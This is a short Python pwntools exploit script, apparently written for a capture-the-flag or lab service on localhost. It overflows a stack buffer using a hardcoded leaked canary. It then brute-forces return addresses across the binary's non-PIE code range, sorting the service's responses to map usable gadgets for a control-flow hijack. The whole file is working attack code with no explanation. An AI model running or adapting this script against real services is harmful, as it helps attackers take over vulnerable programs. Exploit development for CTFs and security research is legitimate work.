#!/usr/bin/env python3
# NON-PIE confirmed (ret=0x401402). Map alive returns over 0x400000-0x402000 with correct payload.
from pwn import *
context.log_level="error"
H,P,OFF="127.0.0.1",4243,72
PROMPT=b"gotten into: "; RECV=b"Input received"
CANARY=0x0a06cb0ac4f9cd00
PRE=b"A"*OFF+p64(CANARY)+b"B"*8
def cls(addr):
    try: r=remote(H,P)
    except: return "NOCONN",b""
    try:
        r.recvuntil(PROMPT, timeout=1.0)
        r.send(PRE+p64(addr))
        d=r.recvuntil(RECV, timeout=1.0)
        try:
            d2=r.recvuntil(PROMPT, timeout=1.0)
            return "ALIVE", d2[:40]
        except PwnlibException:
            return "HANG", b""
    except EOFError: return "CRASH",b""
    except Exception: return "ERR",b""
    finally:
        try: r.close()
        except: pass
alive=[]
for a in range(0x400000,0x402000):
    st,extra=cls(a)
    if st in ("ALIVE","HANG"):
        alive.append((a,st)); print("0x%06x %s %r"%(a,st,extra)); sys.stdout.flush()
    if a%0x200==0: print("...0x%06x alive=%d"%(a,len(alive))); sys.stdout.flush()
print("DONE alive=%d"%len(alive)); sys.stdout.flush()
